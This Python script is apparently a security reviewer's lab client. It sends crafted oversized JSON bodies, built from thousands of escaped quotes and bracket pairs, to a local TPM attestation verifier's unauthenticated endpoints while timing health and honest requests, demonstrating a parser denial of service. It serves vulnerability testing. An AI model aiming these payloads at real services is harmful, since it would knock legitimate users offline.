"""Skeptic (diff-system) DS-1 live client. Talks ONLY to 127.0.0.1:PORT (the skeptic's own verifier, see ds1_live.sh).

usage: python3 ds1_live_client.py PORT
  P0  sanity: /healthz and an HONEST POST /v1/sessions (public EK/AK/EK certificate of tests/vectors/tgos-dev-protected)
  P1  ONE crafted 1 MiB POST /v1/sessions (unauthenticated; 1024 escaped quotes in one unterminated string, 9 '[]'),
      while a prober sends GET /healthz every 0.2 s and an honest session request every 1 s (own latencies)
  P2  fire-and-forget: 3 crafted 1 MiB session bodies, each socket closed right after sending (the attacker never waits),
      then the latency of the next /healthz and of an honest session request
  P3  evidence path: honest session opened with the genuine public data, then ONE crafted 256 KiB evidence body
      (8,192 escaped quotes, 33 '[]') to /v1/sessions/<sid>/evidence, while probing as in P1
"""
from __future__ import annotations

import base64
import json
import socket
import sys
import threading
import time
from pathlib import Path

sys.dont_write_bytecode = True
PORT = int(sys.argv[1])
VEC = Path("/srv/tgos-lab/repo/tests/vectors/tgos-dev-protected")
BS, QT = b"\\", b'"'


def crafted(n_esc: int, size: int, pairs: int) -> bytes:
    head, tail = QT + (BS + QT) * n_esc, b"[]" * pairs
    return head + b"a" * (size - len(head) - len(tail)) + tail


def first_der(raw: bytes) -> bytes:
    if raw[1] & 0x80:
        n = raw[1] & 0x7F
        return raw[:2 + n + int.from_bytes(raw[2:2 + n], "big")]
    return raw[:2 + raw[1]]


def honest_session_body() -> bytes:
    b64 = lambda p: base64.b64encode(p).decode()  # noqa: E731
    return json.dumps({"ek_public": b64((VEC / "ek.pub").read_bytes()), "ak_public": b64((VEC / "ak.pub").read_bytes()),
                       "ek_certificate": b64(first_der((VEC / "ek-rsa-cert.der").read_bytes()))}).encode()


def http(method: str, path: str, body: bytes = b"", wait: bool = True, timeout: float = 600) -> tuple[str, bytes, float]:
    t = time.monotonic()
    s = socket.create_connection(("127.0.0.1", PORT), timeout=timeout)
    try:
        s.sendall(f"{method} {path} HTTP/1.1\r\nHost: x\r\nContent-Type: application/json\r\nContent-Length: {len(body)}"
                  f"\r\nConnection: close\r\n\r\n".encode() + body)
        if not wait:
            return "(not read: socket closed by the client)", b"", time.monotonic() - t
        data = b""
        while chunk := s.recv(65536):
            data += chunk
    except OSError as exc:
        return f"{type(exc).__name__}: {exc}", b"", time.monotonic() - t
    finally:
        s.close()
    head, _, rest = data.partition(b"\r\n\r\n")
    return head.split(b"\r\n", 1)[0].decode(errors="replace"), rest, time.monotonic() - t


HONEST = honest_session_body()


class Prober:
    """Two independent client threads: GET /healthz every 0.2 s, and an honest POST /v1/sessions every 1 s.
    Records (kind, latency, status) per request."""

    def __init__(self):
        self.seen: list[tuple[str, float, str]] = []
        self._stop = threading.Event()
        self._ts = [threading.Thread(target=self._run, args=("healthz", "GET", "/healthz", b"", 0.2), daemon=True),
                    threading.Thread(target=self._run, args=("honest-session", "POST", "/v1/sessions", HONEST, 1.0),
                                     daemon=True)]

    def _run(self, kind: str, method: str, path: str, body: bytes, pause: float):
        while not self._stop.is_set():
            line, _, dt = http(method, path, body)
            self.seen.append((kind, round(dt, 2), line.split(" ", 1)[-1]))
            self._stop.wait(pause)

    def __enter__(self):
        for t in self._ts:
            t.start()
        return self

    def __exit__(self, *exc):
        self._stop.set()
        for t in self._ts:
            t.join()

    def summary(self) -> str:
        h = [x[1] for x in self.seen if x[0] == "healthz"]
        s = [x[1] for x in self.seen if x[0] == "honest-session"]
        return (f"{len(h)} /healthz probes, slowest {max(h, default=0):.2f} s; {len(s)} honest session requests, slowest "
                f"{max(s, default=0):.2f} s; statuses {sorted(set(x[2] for x in self.seen))}")


def p0():
    print("\n## P0 sanity")
    for _ in range(2):
        line, _, dt = http("GET", "/healthz")
        print(f"   GET /healthz -> {line} in {dt:.3f} s")
    line, body, dt = http("POST", "/v1/sessions", HONEST)
    print(f"   honest POST /v1/sessions ({len(HONEST)} B, genuine public EK/AK/cert) -> {line} in {dt:.3f} s")


def p1():
    body = crafted(1024, 1024 * 1024, 9)
    print(f"\n## P1 one crafted POST /v1/sessions, {len(body)} B, backslashes {body.count(BS)}, quotes {body.count(QT)}, "
          f"opening brackets {body.count(b'[')}")
    with Prober() as pr:
        time.sleep(0.5)
        line, rbody, dt = http("POST", "/v1/sessions", body)
        time.sleep(0.3)
    print(f"   crafted request answered after {dt:.2f} s: {line} {rbody[:110].decode(errors='replace')}")
    print(f"   meanwhile: {pr.summary()}")
    print(f"   probes: {pr.seen[:10]}{' ...' if len(pr.seen) > 10 else ''}")


def p2():
    body = crafted(1024, 1024 * 1024, 9)
    print("\n## P2 fire-and-forget: 3 crafted 1 MiB session bodies, client closes each socket right after sending")
    t0 = time.monotonic()
    ts = [threading.Thread(target=http, args=("POST", "/v1/sessions", body), kwargs={"wait": False}) for _ in range(3)]
    for t in ts:
        t.start()
    for t in ts:
        t.join()
    sent = time.monotonic() - t0
    time.sleep(0.3)
    line, _, dt = http("GET", "/healthz")
    print(f"   all 3 bodies sent in {sent:.2f} s; the attacker is gone. Next GET /healthz -> {line} after {dt:.2f} s")
    line, _, dt = http("POST", "/v1/sessions", HONEST)
    print(f"   then an honest POST /v1/sessions -> {line} after {dt:.2f} s")


def p3():
    line, rbody, _ = http("POST", "/v1/sessions", HONEST)
    if " 200 " not in line:
        print(f"\n## P3 skipped: could not open a session: {line} {rbody[:200]!r}")
        return
    sid = json.loads(rbody)["session_id"]
    body = crafted(8192, 256 * 1024, 33)
    print(f"\n## P3 evidence path: session {sid[:8]}... opened with the genuine public data; ONE crafted evidence body "
          f"{len(body)} B, backslashes {body.count(BS)}, opening brackets {body.count(b'[')}")
    with Prober() as pr:
        time.sleep(0.5)
        line, rbody, dt = http("POST", f"/v1/sessions/{sid}/evidence", body)
        time.sleep(0.3)
    print(f"   crafted evidence answered after {dt:.2f} s: {line} {rbody[:110].decode(errors='replace')}")
    print(f"   meanwhile: {pr.summary()}")


for ph in (p0, p1, p2, p3):
    ph()
line, _, dt = http("GET", "/healthz")
print(f"\n## after all phases: GET /healthz -> {line} in {dt:.3f} s")
